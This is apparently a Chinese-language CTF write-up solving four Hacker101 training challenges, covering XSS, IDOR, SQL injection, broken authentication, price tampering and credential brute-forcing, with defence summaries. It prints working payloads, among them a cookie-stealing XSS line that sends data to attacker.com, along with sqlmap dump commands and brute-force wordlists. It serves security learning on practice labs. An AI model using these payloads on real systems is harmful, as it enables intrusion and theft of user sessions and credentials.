---
title: 'Hacker101 CTF Writeup: 四道题目完整解题过程'
description: Hacker101 CTF 平台四道题目完整解题报告，涵盖 XSS、IDOR、SQL注入、目录爆破、凭证爆破、价格篡改等 Web 漏洞利用技术，记录从信息收集到漏洞利用的完整攻击链复现。
category: program-analysis
tags:
- Hacker101
- CTF
- Writeup
- XSS
- IDOR
- SQL注入
- 目录爆破
- 凭证爆破
- 价格篡改
- Web安全
- 渗透测试
- HackerOne
date: 2024-01-15
updated: '2026-11-18'
---

## 概述

本页面整理自 0w1Club 微信归档文章，记录 Hacker101 CTF 平台四道练习题目的完整解题过程。Hacker101 是 HackerOne 推出的免费安全培训平台，完成 CTF 挑战可获得 Private Program 邀请资格。四道题目分别为：

1. **A little something to get you started** (1×1 分) — 入门热身
2. **Micro-CMS v1** (4×2 分) — XSS、IDOR、SQL 注入
3. **Micro-CMS v2** (3×3 分) — SQL 注入、认证绕过、API 测试
4. **Petshop Pro** (3×3 分) — 价格篡改、目录爆破、凭证爆破、XSS

涉及核心技术点：反射型/存储型 XSS、不安全直接对象引用 (IDOR)、联合查询注入、报错注入、SQLMap 自动化利用、认证逻辑缺陷、HTTP 头篡改、目录枚举、弱口令爆破、业务逻辑价格篡改。

---

## 挑战一：A little something to get you started (1×1)

### 题目描述
入门级热身题，仅需查看页面源码即可获得 Flag。

### 解题过程
1. 打开题目页面，按 `F12` 打开开发者工具
2. 切换到 **Elements / Sources** 面板查看 HTML 源码
3. 在注释或隐藏元素中发现 Flag

### 技术要点
- **信息收集基础**：前端源码审查、开发者工具使用
- **隐藏信息发现**：HTML 注释、隐藏输入框、JS 变量中常藏匿敏感信息

> 关联页面：[[attack-defense-world-beginner-web-writeup]] 中「view-source 信息泄露」同类技术点

---

## 挑战二：Micro-CMS v1 (4×2)

Micro-CMS v1 是一个简易内容管理系统，包含文章创建、编辑、查看功能，存在三类漏洞共四个 Flag。

### Flag 1-2：存储型 XSS (2 个 Flag)

#### 漏洞成因
编辑页面的 **标题** 与 **内容** 两个输入字段均未对用户输入进行过滤或转义，直接存入数据库并在前端渲染时原样输出。

#### 利用过程
1. 访问 `/edit` 页面创建新文章
2. 在 **标题** 字段注入 XSS Payload：`<script>alert(1)</script>` 或 `<img src=x onerror=alert(1)>`
3. 在 **内容** 字段同样注入 Payload
4. 保存后访问文章页面，Payload 触发弹窗，分别获得两个 Flag

#### 关键技术
- **存储型 XSS**：恶意脚本持久化存储于服务端，受害者访问页面即触发
- **双注入点**：标题与内容分别对应独立 Flag，需分别利用
- **绕过思路**：若有长度限制，可使用短 Payload（如 `<svg/onload=alert(1)>`）；若过滤 `<script>`，尝试事件处理器、编码绕过

> 关联页面：
> - [[pikachu-target-writeup-part2-xss]] — Pikachu 靶场 XSS 全类型复现（反射型、存储型、DOM 型、盲打）
> - [[xss-haozi-lab-walkthrough]] — XSS HaoZi 靶场 19 关通关技巧（过滤绕过、编码转义、上下文逃逸）
> - [[xd-security-xss-vulnerability-notes-day25-28]] — XD安全课程 XSS 实战渗透演示、HttpOnly 绕过、WAF 绕过策略
> - [[http-header-forgery-stored-xss]] — HTTP 头伪造导致存储型 XSS 成因与案例

---

### Flag 3：IDOR (不安全直接对象引用)

#### 漏洞成因
- 创建文章后观察 URL 规律：`/page?id=11`（起始 ID 为 11）
- 系统预置文章 ID 为 2-10，直接访问 `/page?id=2` 返回 **403 Forbidden**
- 但 `/edit?id=2` 接口**未进行权限校验**，可直接读取任意文章内容

#### 利用过程
1. 遍历 ID 2-10 访问 `/edit?id={n}`
2. 响应中包含对应文章内容及 Flag
3. 共可获取 9 篇预置文章，其中包含 Flag 3

#### 关键技术
- **IDOR 核心**：对象引用（ID）可预测 + 缺失授权检查 = 越权访问
- **接口差异利用**：`/page` 做了权限控制，`/edit` 未控制，横向对比发现逻辑不一致
- **自动化枚举**：可编写脚本批量请求 `/edit?id=` 遍历

> 关联页面：
> - [[xd-security-logic-vulnerability-notes-day33-36]] — 逻辑漏洞核心类型：水平/垂直越权、IDOR、多阶段绕过、支付篡改
> - [[ecommerce-idor-pii-leakage-case-study]] — 电商平台隐藏结账接口 IDOR 越权读取地址 + CSRF Token 泄露放大危害
> - [[api-business-logic-phone-enumeration]] — 注册校验接口无限制配合脱敏回显导致手机号枚举（同属业务逻辑缺陷）

---

### Flag 4：SQL 注入 (报错型 / 联合查询)

#### 漏洞成因
`/edit` 接口的 `id` 参数直接拼接进 SQL 查询，未使用参数化查询或输入校验。

#### 利用过程
1. 在 `/edit?id=11` 后添加单引号：`/edit?id=11'` → 页面报错，回显 SQL 语法错误
2. 确认注入点后，构造联合查询 Payload：
   ```
   /edit?id=11 UNION SELECT 1,flag,3,4 FROM flags--
   ```
   （需先通过 `ORDER BY` 确定列数，或报错注入直接提取）
3. 响应中直接返回 Flag 内容

#### 关键技术
- **报错注入确认**：单引号触发语法错误回显
- **联合查询注入**：需列数一致、数据类型兼容
- **注释符闭合**：`--` 或 `#` 注释掉后续 SQL
- **自动化工具**：SQLMap 一键跑库表字段

> 关联页面：
> - [[ctfshow-web-sql-injection-bypass-basics]] — CTFshow/BUUCTF SQL 注入基础到进阶绕过技术（intval、正则、进制、位运算、堆叠、报错、盲注、宽字节、二阶）
> - [[sqlmap-comprehensive-guide]] — SQLMap 核心功能、参数详解、漏洞扫描枚举实战、OS Shell、文件读写
> - [[mysql-duplicate-entry-error-based-sqli]] — MySQL 基于 Duplicate Entry 报错注入原理与实战提取示例
> - [[code-audit-art-series-intro]] — 代码审计视角的 SQL 注入成因：缺乏整型转换、单引号保护、UNION 联合查询利用链

---

## 挑战三：Micro-CMS v2 (3×3)

Micro-CMS v2 在 v1 基础上增加了用户认证系统，漏洞更隐蔽。

### Flag 1：登录处 SQL 注入 (联合查询绕过认证)

#### 漏洞成因
登录接口将 `username` 直接拼接进 SQL：
```sql
SELECT * FROM users WHERE username = 'input' AND password = 'hash'
```

#### 利用过程
1. 抓包登录请求，观察报错信息泄露 SQL 结构
2. 构造 Payload 绕过认证：
   ```
   username: admin' UNION SELECT 1,2,3-- 
   password: 任意值
   ```
   或经典万能密码：`admin' OR '1'='1`
3. 成功以 `admin` 身份登录，进入 `/private` 页面获得 Flag 1

#### 关键技术
- **报错信息利用**：数据库报错回显表结构、列名
- **UNION 注入绕过认证**：构造符合列数的虚拟记录，使查询返回攻击者可控数据
- **注释符处理**：MySQL 使用 `-- `（注意空格）或 `#`

> 关联页面：同 [[ctfshow-web-sql-injection-bypass-basics]]、[[sqlmap-comprehensive-guide]]

---

### Flag 2：SQLMap 自动化跑库 + 凭证复用登录

#### 利用过程
1. 登录成功后，页面提示需挖掘真实账号密码
2. 使用 SQLMap 对登录接口自动化注入：
   ```bash
   sqlmap -u "http://target/login" --data="username=test&password=test" -p username --dbs --batch
   sqlmap -u "http://target/login" --data="username=test&password=test" -p username -D dbname --tables --batch
   sqlmap -u "http://target/login" --data="username=test&password=test" -p username -D dbname -T users --dump --batch
   ```
3. 导出 `users` 表获得明文/哈希密码
4. 若为哈希，使用在线解密或字典离线破解
5. 使用真实凭证登录，获得 Flag 2

#### 关键技术
- **SQLMap 自动化流程**：库 → 表 → 列 → 数据
- **凭证复用**：同一套凭证在多处系统通用（横向移动前奏）
- **哈希破解**：MD5/BCrypt 等常见算法离线撞库

> 关联页面：
> - [[credential-stuffing-password-hygiene]] — 弱口令/撞库攻击在直播平台后台的长期潜伏案例
> - [[xd-security-src-vulnerability-hunting-notes-day86-88]] — SRC 漏洞挖掘中默认弱口令利用、FOFA 语法与指纹识别

---

### Flag 3：API 测试 / 认证逻辑缺陷 (Cookie 缺失导致信息泄露)

#### 漏洞成因
- CMS v2 新增 API 接口，修改文章需发送 `POST /api/save` 并携带 Cookie
- 服务端校验逻辑：**仅当 Cookie 存在时才验证权限**；若请求**完全不携带 Cookie**，则跳过鉴权并返回敏感信息（Flag）

#### 利用过程
1. 抓包修改文章保存请求
2. 尝试篡改 HTTP 方法（POST→GET）、删除 Referer、删除 Cookie
3. **删除 Cookie 后**直接返回 Flag 3
4. 验证：保留 Cookie 则返回 404/403

#### 关键技术
- **认证逻辑反向**：`if (cookie) { check_auth() } else { leak_flag() }` 典型负向逻辑缺陷
- **HTTP 头篡改测试**：系统性删除/修改 Cookie、Referer、Origin、User-Agent、X-Forwarded-For 等头部
- **接口差异分析**：对比 v1/v2 API 行为差异，发现鉴权逻辑变更

> 关联页面：
> - [[burpsuite-basics-tutorial]] — Burp Suite Intruder 四大爆破模式、Repeater 手工篡改请求头实战
> - [[cookie-security-fundamentals]] — Cookie 结构、同源策略、HttpOnly/Secure 标志、路径覆盖攻击四大风险场景
> - [[xd-security-csrf-ssrf-rce-notes-day29-30]] — CSRF 跨站请求伪造原理、SSRF 内网探测、RCE 经典案例复现

---

## 挑战四：Petshop Pro (3×3)

电商宠物商店模拟站，涉及业务逻辑、认证、前端漏洞。

### Flag 1：价格篡改 (业务逻辑漏洞)

#### 漏洞成因
结账接口 `/checkout` 接收前端提交的 `price` 参数，**服务端未校验价格合法性**，直接以提交价格创建订单。

#### 利用过程
1. 加购商品，进入结账页面
2. 抓包 `POST /checkout` 请求，修改 `price` 字段为 `0` 或负数、极小值
3. 提交订单，系统按篡改价格计算，返回 Flag 1

#### 关键技术
- **客户端不可信原则**：所有业务参数（价格、数量、折扣、用户 ID）必须服务端二次校验
- **参数篡改测试清单**：价格、数量、优惠码、用户 ID、商品 ID、运费
- **自动化检测**：可编写脚本批量测试各参数边界值

> 关联页面：
> - [[xd-security-logic-vulnerability-notes-day33-36]] — 逻辑漏洞核心类型：支付篡改、多阶段绕过、验证码/Token 绕过
> - [[ecommerce-idor-pii-leakage-case-study]] — 电商隐藏接口 IDOR 越权修改收货地址 + CSRF Token 泄露

---

### Flag 2：目录爆破 + 凭证爆破 (弱口令)

#### 漏洞成因
- 后台登录入口未在前端链接中暴露，需目录枚举发现
- 登录接口**无频率限制**、**用户名存在性回显**（用户名错误 vs 密码错误不同提示）
- 使用弱口令字典可枚举用户名并破解密码

#### 利用过程
1. **目录爆破**：使用 `dirb` / `gobuster` / `ffuf` 扫描发现 `/admin` 或 `/login` 入口
   ```bash
   gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
   ```
2. **用户名枚举**：通过错误提示差异（"用户名不存在" vs "密码错误"）确认有效用户名
3. **密码爆破**：使用 SecLists 字典对确认的用户名进行弱口令爆破
   - 用户名字典：`SecLists/Usernames/Names/names.txt`
   - 密码字典：`SecLists/Passwords/darkweb2017-top10000.txt`
   ```bash
   # Kali 预装 SecLists
   apt-get -y install seclists
   # 或手动下载
   wget https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/darkweb2017-top10000.txt
   ```
4. 爆破成功获得凭证：`freda / wombat`
5. 登录后台获得 Flag 2

#### 关键技术
- **目录枚举工具**：dirb、gobuster、ffuf、dirsearch，配合扩展名后缀字典
- **用户名枚举利用**：错误回显差异、响应时间差异、重置密码功能回显
- **弱口令爆破策略**：Top N 密码字典 → 组合字典 → 规则变形（Hashcat rules）
- **无频率限制风险**：需配合验证码、账户锁定、IP 限流、WAF 规则防御

> 关联页面：
> - [[pikachu-target-writeup-part1-setup-brute-force]] — Pikachu 靶场暴力破解、验证码绕过、Token 绕过四大实战场景
> - [[ctfshow-web-info-gathering-brute-force]] — CTFshow 信息收集与爆破：源码泄露、Basic Auth 爆破、子域名枚举、mt_rand 种子预测、目录爆破
> - [[xd-security-waf-bypass-techniques-day46-49]] — WAF 绕过实战：代理池、爬虫伪装、Payload 变异、Webshell 混淆
> - [[credential-stuffing-password-hygiene]] — 直播平台后台弱口令导致长期未授权访问案例

---

### Flag 3：后台编辑功能 XSS (标签过滤绕过)

#### 漏洞成因
后台文章编辑功能存在 XSS，但前端/后端对标签有过滤，**仅识别 `<img>` 标签事件触发**，`<svg>`、`<script>` 等被拦截。

#### 利用过程
1. 登录后台，进入编辑页面
2. 尝试常规 Payload 被拦截
3. 构造 `<img>` 标签 Payload：
   ```html
   <img src=x onerror=alert(document.domain)>
   <img src=1 onerror="fetch('http://attacker.com/?c='+document.cookie)">
   ```
4. 保存后触发，获得 Flag 3

#### 关键技术
- **标签白名单/黑名单绕过**：测试各种标签（img、svg、video、audio、iframe、details、marquee 等）
- **事件处理器枚举**：onerror、onload、onmouseover、onfocus、onanimationstart 等
- **编码/嵌套绕过**：实体编码、Unicode、双写绕过（`<im<img>g>`）
- **CSP 绕过**：若有 CSP，需寻找 nonce 泄露、unsafe-inline、CDN 域名白名单等

> 关联页面：
> - [[pikachu-target-writeup-part2-xss]] — htmlspecialchars、href 输出、JS 输出三大输出场景转义防御及绕过
> - [[xss-haozi-lab-walkthrough]] — 19 关过滤绕过：标签属性逃逸、编码转义、上下文注入、HTML 实体编码、长字符绕过
> - [[xd-security-xss-vulnerability-notes-day25-28]] — BeEF、XSStrike 自动化工具实战、WAF 绕过综合策略

---

## 总结与知识图谱

### 核心漏洞类型覆盖

| 漏洞类型 | 出现题目 | 关键利用点 | 防御要点 |
|----------|----------|------------|----------|
| **存储型 XSS** | Micro-CMS v1 (2 Flag)、Petshop Pro | 双注入点、img 标签绕过 | 输出转义、CSP、输入校验、HttpOnly Cookie |
| **IDOR** | Micro-CMS v1 | 接口鉴权不一致、可预测 ID | 随机不可预测 ID、强制授权检查、RBAC |
| **SQL 注入** | Micro-CMS v1/v2 (3 Flag) | 报错回显、UNION 注入、SQLMap 自动化 | 参数化查询、最小权限账号、错误信息不回显、WAF |
| **认证逻辑缺陷** | Micro-CMS v2 | Cookie 缺失跳过鉴权、负向逻辑 | 正向鉴权模式、默认拒绝、统一鉴权中间件 |
| **价格篡改** | Petshop Pro | 客户端参数服务端不校验 | 服务端价格计算、数字签名、订单完整性校验 |
| **目录枚举** | Petshop Pro | 隐藏后台入口、无访问控制 | 重命名后台路径、IP 白名单、VPN/堡垒机访问 |
| **弱口令爆破** | Petshop Pro | 无频控、用户名枚举、弱密码字典 | 复杂密码策略、账户锁定、MFA、限流、验证码 |

### 工具链总结

| 阶段 | 推荐工具 | 关键参数/字典 |
|------|----------|---------------|
| **信息收集** | Burp Suite、浏览器开发者工具 | Proxy、Repeater、Intruder |
| **目录枚举** | gobuster、ffuf、dirsearch | `-w common.txt -x php,html,txt,js` |
| **SQL 注入** | SQLMap、手工构造 Payload | `-p param --batch --dbs --dump` |
| **弱口令爆破** | Burp Intruder、Hydra、Patator | SecLists: `Names/names.txt` + `Passwords/darkweb2017-top10000.txt` |
| **XSS 测试** | 手工构造、XSStrike、BeEF | 标签/事件/编码变形字典 |
| **自动化框架** | POCSuite3、Goby、Nessus | 批量验证、插件化扩展 |

> 关联页面：
> - [[pocsuite3-vulnerability-testing-framework]] — PoC 编写、自动化扫描、渗透测试工具框架
> - [[info-gathering-tools-collection]] — 端口扫描、目录扫描、子域名枚举、指纹识别、WAF/CDN 探测、空间引擎搜索全工具合集
> - [[sqlmap-api-automation]] — SQLMap REST API 自动化批量扫描脚本实现

---

## 实战建议与扩展

1. **方法论沉淀**：每道题复盘「信息收集 → 攻击面分析 → 漏洞验证 → 利用链构造 → 痕迹清理」全流程，建立个人知识库
2. **工具组合拳**：Burp Suite 做核心代理 + SQLMap 跑注入 + gobuster 跑目录 + 自定义脚本跑逻辑漏洞
3. **字典积累**：维护个人常用字典库（目录、用户名、密码、参数、XSS Payload、SQL Payload），持续更新
4. **靶场训练**：推荐 [[ctf-training-platforms-collection]] 中 BWVS、Pikachu、Webug、Sqlilabs、Uploadlabs 等离线靶场系统练习
5. **实战转化**：CTF 技术直接映射到 SRC 漏洞挖掘、渗透测试、红队演练，注意授权合规

> 关联页面：
> - [[ctf-training-platforms-collection]] — 七大主流 CTF Web 靶场离线打包、Docker 部署、视频教程目录
> - [[xd-security-pentest-course-curriculum]] — 小迪安全 88 天系统渗透测试课程大纲、百度网盘资源
> - [[security-career-development-guide]] — 网络安全入门学习路径、误区规避、结构化学习建议

---

## 交叉引用索引

本页面涉及的核心技术点已在知识库中建立详细页面，可通过以下链接深入学习：

- **XSS 进阶**：[[pikachu-target-writeup-part2-xss]]、[[xss-haozi-lab-walkthrough]]、[[xd-security-xss-vulnerability-notes-day25-28]]、[[http-header-forgery-stored-xss]]
- **SQL 注入体系**：[[ctfshow-web-sql-injection-bypass-basics]]、[[sqlmap-comprehensive-guide]]、[[mysql-duplicate-entry-error-based-sqli]]、[[code-audit-art-series-intro]]
- **逻辑漏洞/IDOR**：[[xd-security-logic-vulnerability-notes-day33-36]]、[[ecommerce-idor-pii-leakage-case-study]]、[[api-business-logic-phone-enumeration]]
- **认证/会话安全**：[[cookie-security-fundamentals]]、[[jwt漏洞原理与实战利用]]、[[openid-connect-acr-amr-2fa-bypass]]
- **爆破/枚举工具**：[[pikachu-target-writeup-part1-setup-brute-force]]、[[ctfshow-web-info-gathering-brute-force]]、[[burpsuite-basics-tutorial]]、[[info-gathering-tools-collection]]
- **WAF/防护绕过**：[[xd-security-waf-bypass-techniques-day46-49]]、[[thinkphp-field-method-sql-injection-bypass-360-safe3]]
- **实战案例库**：[[attack-defense-world-beginner-web-writeup]]、[[attack-defense-world-master-advanced-writeup]]、[[vulnhub-platform-resource-index]]、[[upload-labs-file-upload-bypass-writeup]]

---

*本页面基于 0w1Club 微信归档文章整理，旨在构建结构化、可交叉引用的 CTF Writeup 知识库。如发现技术细节疏漏或需补充新利用链，欢迎更新维护。*

## 来源

- [3072-201906-202301_21](../sources/3072-201906-202301_21.md)
